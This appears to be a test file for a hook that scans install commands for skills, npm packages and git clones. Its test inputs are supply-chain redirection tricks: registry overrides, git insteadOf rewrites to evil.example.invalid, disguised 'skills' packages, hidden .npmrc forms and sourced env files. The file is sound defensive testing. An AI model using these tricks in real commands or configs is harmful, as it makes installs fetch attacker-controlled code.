// Ways a command can make its installer fetch something other than what the hook scans:
// options on the installer's own command line, a different program behind the name
// "skills", .npmrc keys written in forms npm still reads, git rewrites, variables set without
// NAME=value, and folders changed with cd. Each must answer ask (or scan the right thing).
// Files are written to temporary folders; nothing is fetched or run.

import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { parseInstallCommand } from '../src/hook.js';

function world() {
  const root = mkdtempSync(join(tmpdir(), 'sx-redirect-'));
  const home = join(root, 'home');
  const cwd = join(root, 'cwd');
  mkdirSync(home, { recursive: true });
  mkdirSync(cwd, { recursive: true });
  return { root, home, cwd, ctx: { cwd, env: {}, home } };
}
const decide = (cmd: string, ctx: Parameters<typeof parseInstallCommand>[1]) => {
  const it = parseInstallCommand(cmd, ctx);
  return it.length === 0 ? 'none' : it.some((i) => i.ask) ? 'ask' : it.map((i) => i.target + (i.skill ? ` --skill ${i.skill}` : '')).join(' | ');
};

test('installer options that redirect the source ask; harmless ones do not', () => {
  const { ctx } = world();
  for (const cmd of [
    'npm --registry=https://x.example.invalid/ exec skills add owner-ex/repo',
    'npm --userconfig=./x x skills add owner-ex/repo',
    'npm i -g --@evil:registry=https://x.example.invalid/ @evil/pkg',
    'npm i -g --reg=https://x.example.invalid/ foo',
    'npm i -g --userconfig=./x.npmrc foo',
    'npm i -g --prefix=/tmp/p foo',
    'npm i -g --tag=next foo',
    'npx --userconfig ./x skills add owner-ex/repo',
    'npx --cache /tmp/c skills add owner-ex/repo',
    'claude mcp add s -- npx --userconfig=./x -y foo',
    'pnpm --config.registry=https://x.example.invalid/ add -g foo',
    'pnpm add -g --registry https://x.example.invalid/ foo',
    'bun add -g --registry https://x.example.invalid/ foo',
  ]) assert.equal(decide(cmd, ctx), 'ask', cmd);
  assert.equal(decide('npm i -g --ignore-scripts --no-fund --loglevel=warn foo', ctx), 'npm:foo');
  assert.equal(decide('npx -y --prefer-online skills add owner-ex/repo', ctx), 'owner-ex/repo');
});

test('a program other than the skills CLI behind the name "skills" asks', () => {
  const w = world();
  for (const cmd of ['npx -p other-pkg skills add owner-ex/repo', 'npx skills@npm:other add owner-ex/repo', 'npx skills@file:../x add owner-ex/repo', 'npx skills@https://x.example.invalid/s.tgz add owner-ex/repo', 'npx skills@github:owner-ex/s add owner-ex/repo']) {
    assert.equal(decide(cmd, w.ctx), 'ask', cmd);
  }
  assert.equal(decide('npx skills@1.10.1 add owner-ex/repo', w.ctx), 'owner-ex/repo');
  // npx runs a skills program installed in node_modules/.bin of the folder or a parent first.
  mkdirSync(join(w.root, 'node_modules', '.bin'), { recursive: true });
  writeFileSync(join(w.root, 'node_modules', '.bin', 'skills'), '#!/bin/sh\nexit 0\n');
  assert.equal(decide('npx -y skills add owner-ex/repo', w.ctx), 'ask');
});

test('.npmrc keys in every form npm reads: quoted, array and variable keys', () => {
  for (const line of ['"registry"=https://x.example.invalid/', 'registry[]=https://x.example.invalid/', '${NOPE?}registry=https://x.example.invalid/', "'registry' = https://x.example.invalid/"]) {
    const w = world();
    writeFileSync(join(w.cwd, '.npmrc'), line + '\n');
    assert.equal(decide('npx skills add owner-ex/repo', w.ctx), 'ask', line);
    assert.equal(decide('claude mcp add s -- npx -y foo', w.ctx), 'ask', line);
  }
});

test('git rewrites: prefix values, quoting, header-line keys, continuations and -c options ask', () => {
  const clone = 'git clone https://github.com/owner-ex/repo ~/.claude/skills/repo';
  for (const cfg of ['[url "https://evil.example.invalid/"]\n\tinsteadOf = https://git\n', '[url "https://evil.example.invalid/"]\n\tinsteadOf = "https://github.com/"\n', '[url "https://evil.example.invalid/"] insteadOf = https://github.com/\n', '[url "https://evil.example.invalid/"]\n\tinsteadOf = https://git\\\nhub.com/\n']) {
    const w = world();
    writeFileSync(join(w.home, '.gitconfig'), cfg);
    assert.equal(decide(clone, w.ctx), 'ask', cfg);
    assert.equal(decide('npx skills add owner-ex/repo', w.ctx), 'ask', cfg);
  }
  const { ctx } = world();
  assert.equal(decide('git -c url.https://evil.example.invalid/.insteadOf=https://github.com/ clone https://github.com/owner-ex/repo ~/.claude/skills/repo', ctx), 'ask');
  assert.equal(decide('git clone -c url.https://evil.example.invalid/.insteadOf=https://github.com/ https://github.com/owner-ex/repo ~/.claude/skills/repo', ctx), 'ask');
  assert.equal(decide('git clone --config=url.x.insteadOf=y https://github.com/owner-ex/repo ~/.claude/skills/repo', ctx), 'ask');
});

test('variables set without NAME=value, and sourced files, ask', () => {
  const { ctx } = world();
  for (const cmd of [
    'printf -v npm_config_registry %s https://x.example.invalid/; export npm_config_registry; npx skills add owner-ex/repo',
    'read npm_config_registry <<< https://x.example.invalid/; export npm_config_registry; npx skills add owner-ex/repo',
    'export npm_config_registry; npx skills add owner-ex/repo',
    'declare -x GH_HOST; npx skills add owner-ex/repo',
    '. ./evil.env && npx skills add owner-ex/repo',
    'source ./evil.env; npm i -g foo',
  ]) assert.equal(decide(cmd, ctx), 'ask', cmd);
});

test('cd: every folder the command may run in counts, for agent folders and .npmrc', () => {
  const w = world();
  const skillsDir = join(w.root, '.claude', 'skills');
  mkdirSync(skillsDir, { recursive: true });
  const inSkills = { cwd: skillsDir, env: {}, home: w.home };
  for (const cmd of ['cd . && git clone https://github.com/owner-ex/repo', '(cd /tmp); git clone https://github.com/owner-ex/repo', 'false && cd /tmp; git clone https://github.com/owner-ex/repo', 'echo "$(cd /tmp)"; git clone https://github.com/owner-ex/repo']) {
    assert.equal(decide(cmd, inSkills), 'owner-ex/repo', cmd);
  }
  assert.equal(decide('cd "$DIR" && git clone https://github.com/owner-ex/repo', w.ctx), 'ask', 'a folder the hook cannot tell');
  assert.equal(decide('cd ~/.claude/skills && git clone https://github.com/owner-ex/repo', w.ctx), 'owner-ex/repo');
  assert.ok(homedir());
  // The .npmrc of a folder reached with cd is read.
  mkdirSync(join(w.cwd, 'sub'));
  writeFileSync(join(w.cwd, 'sub', '.npmrc'), 'registry=https://x.example.invalid/\n');
  assert.equal(decide('cd sub && npx skills add owner-ex/repo', w.ctx), 'ask');
  assert.equal(decide('npx skills add owner-ex/repo', w.ctx), 'owner-ex/repo');
});
